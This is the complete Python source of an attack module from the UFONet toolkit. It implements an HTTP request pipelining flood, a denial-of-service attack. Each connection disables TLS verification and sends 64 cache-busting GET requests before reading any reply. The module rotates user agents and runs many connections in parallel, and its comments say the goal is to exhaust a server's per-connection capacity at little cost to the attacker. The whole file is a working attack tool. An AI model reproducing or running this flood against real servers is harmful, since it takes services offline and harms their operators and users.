#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import socket, random, ssl, threading, time
from concurrent.futures import ThreadPoolExecutor
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip

# UFONet HTTP Request Pipelining Flood (PIPELINE)
# HTTP/1.1 keep-alive lets a client send request after request on one socket
# without waiting for any reply. Pipelining N requests per connection turns
# the target's per-connection accounting into the bottleneck while the client
# pays almost nothing

BATCH = 64 # requests pipelined per keep-alive connection
def _agents():
    try:
        with open("core/txt/user-agents.txt") as f:
            ua = [l.strip() for l in f if l.strip()]
        if ua:
            return ua
    except Exception:
        pass
    return ["Mozilla/5.0 (X11; Linux x86_64; rv:135.0) Gecko/20100101 Firefox/135.0"]

USER_AGENTS = _agents() # rotate through the shared user-agents list

def parse_target(ip):
    """host[:port] from a target URL: scheme, userinfo and path stripped."""
    from urllib.parse import urlparse
    if "://" in ip:
        parsed = urlparse("//" + ip if not ip.startswith(("http://", "https://")) else ip)
        ip = parsed.hostname or ""
        if parsed.port:
            return ip, parsed.port
        return ip, 443 if (parsed.scheme or "http") == "https" else 80
    port = 80
    if ip.startswith('http://'):
        ip = ip.replace('http://', '')
    elif ip.startswith('https://'):
        ip = ip.replace('https://', '')
        port = 443
    ip = ip.split('/', 1)[0]
    if ':' in ip:
        host_part, _, port_part = ip.partition(':')
        if port_part.isdigit():
            ip = host_part
            port = int(port_part)
    return ip, port

def pipelined(ip, port, batch=BATCH, cfg=None, host=None):
    """One keep-alive connection, `batch` requests written before any read."""
    if cfg is None:
        cfg = AttackConfig()
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(cfg.connect_timeout(10))
    sock.connect((ip, port))
    if port == 443:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=ip)
    headers = cfg.headers({'Cache-Control': 'no-cache', 'Connection': 'keep-alive'})
    if 'User-Agent' not in headers:
        headers['User-Agent'] = random.choice(USER_AGENTS).strip()
    if 'Host' not in headers:
        headers['Host'] = host or ip
    head = "".join(name + ": " + value + "\r\n" for name, value in headers.items())
    sent = 0
    try:
        for _ in range(batch):
            cache_buster = "%08x" % random.getrandbits(32)
            req = "GET /?cb=" + cache_buster + " HTTP/1.1\r\n" + head + "\r\n"
            sock.sendall(req.encode())
            sent += 1
        while True:
            data = sock.recv(65536)  # drain the replies so the socket stays usable
            if not data:
                break
    except (OSError, socket.error, ssl.SSLError):
        pass
    finally:
        try:
            sock.close()
        except (OSError, socket.error):
            pass
    return sent

class PIPELINE(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] HTTP Request Pipelining Flood (PIPELINE) is ready to fire: [" , rounds, "links ]")
        ip, port = parse_target(target)
        try:
            ip = resolve_target_ip(ip, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [PIPELINE] " + str(_gate))
            return
        workers = min(max(1, int(rounds)), cfg.worker_count())
        def link(_index):
            try:
                pipelined(ip, port, cfg=cfg)
            except Exception:
                pass
        with ThreadPoolExecutor(max_workers=workers) as pool:
            for index in range(0, int(rounds)):
                pool.submit(link, index)
                print("[Info] [AI] [PIPELINE] Pipelining batch on link ["+str(index+1)+"] -> [DELUGING!]")
                cfg.pace(default=0.05)

    def _link(self, ip, port):
        try:
            pipelined(ip, port)
        except Exception:
            pass
